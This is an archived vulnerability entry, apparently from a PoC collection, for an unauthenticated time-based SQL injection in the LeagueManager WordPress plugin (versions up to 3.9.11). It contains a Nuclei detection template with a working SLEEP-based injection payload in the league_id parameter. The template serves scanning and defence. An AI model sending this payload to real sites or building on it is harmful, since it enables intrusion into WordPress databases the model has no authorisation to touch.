---
title: 'leaguemanager-sql-injection: LeagueManager <= 3.9.11 - SQL Injection'
cve: ''
severity: 高危
type: ''
vendor: ''
product: LeagueManager
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/leaguemanager-sql-injection.yaml
biupoc_url: https://poc.biu.life/ti/8-3rKnYiGYf2dPyjFaBeuTbs0M5HVcmyO36wgMRVIeGIL3rFoRy3gGiCf56gHbT1lpzGQ5MIZjvnGP2F9rKSFbdAaJgSq_7-vAb4N6-M
references:
- https://www.exploit-db.com/exploits/37182
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/leaguemanager/leaguemanager-381-sql-injection
- https://www.acunetix.com/vulnerabilities/web/wordpress-plugin-leaguemanager-sql-injection-3-8/
- https://s4e.io/tools/leaguemanager-sql-injection
- https://www.fortiguard.com/encyclopedia/ips/34947
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/leaguemanager-sql-injection.yaml
---

# leaguemanager-sql-injection: LeagueManager <= 3.9.11 - SQL Injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/8-3rKnYiGYf2dPyjFaBeuTbs0M5HVcmyO36wgMRVIeGIL3rFoRy3gGiCf56gHbT1lpzGQ5MIZjvnGP2F9rKSFbdAaJgSq_7-vAb4N6-M) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：LeagueManager
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

The plugin does not sanitise and escape a parameter before using it in a SQL statement via an AJAX action (available to unauthenticated users), leading to an SQL injection.

## PoC

```yaml
id: leaguemanager-sql-injection

info:
  name: LeagueManager <= 3.9.11 - SQL Injection
  author: theamanrawat
  severity: critical
  description: |
    The plugin does not sanitise and escape a parameter before using it in a SQL statement via an AJAX action (available to unauthenticated users), leading to an SQL injection.
  reference:
    - https://wpscan.com/vulnerability/f3be48f5-ae2c-4e27-80ca-664829b8fba3
    - https://wordpress.org/plugins/leaguemanager/
  classification:
    cwe-id: CWE-89
  metadata:
    verified: true
    max-request: 1
  tags: time-based-sqli,wpscan,sqli,wp,wp-plugin,wordpress,leaguemanager,unauth,vuln

http:
  - raw:
      - |
        @timeout: 10s
        GET /?season=1&league_id=1season=1&league_id=1'+AND+(SELECT+1909+FROM+(SELECT(SLEEP(6)))ZiBf)--+qODp&match_day=1&team_id=1&match_day=1&team_id=1 HTTP/1.1
        Host: {{Hostname}}

    matchers:
      - type: dsl
        dsl:
          - 'duration>=6'
          - 'status_code == 200'
          - 'contains(content_type, "text/html")'
          - 'contains(body, "LeagueManagerAjaxL10n")'
        condition: and
# digest: 4a0a0047304502205e48ea78a9fa7c0d09dc07f706430acfa57791acb6108614edff6077ce7b922b022100812b0c784953f115dca770208c17e882476752e95fdca5db8981d6bfa0f80193:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_leaguemanager-sql-injection-leaguemanager-3-9-11-sql-injection.yaml`](../../pocs/2025/2025_leaguemanager-sql-injection-leaguemanager-3-9-11-sql-injection.yaml)


## 参考链接

- https://www.exploit-db.com/exploits/37182
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/leaguemanager/leaguemanager-381-sql-injection
- https://www.acunetix.com/vulnerabilities/web/wordpress-plugin-leaguemanager-sql-injection-3-8/
- https://s4e.io/tools/leaguemanager-sql-injection
- https://www.fortiguard.com/encyclopedia/ips/34947
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/leaguemanager-sql-injection.yaml
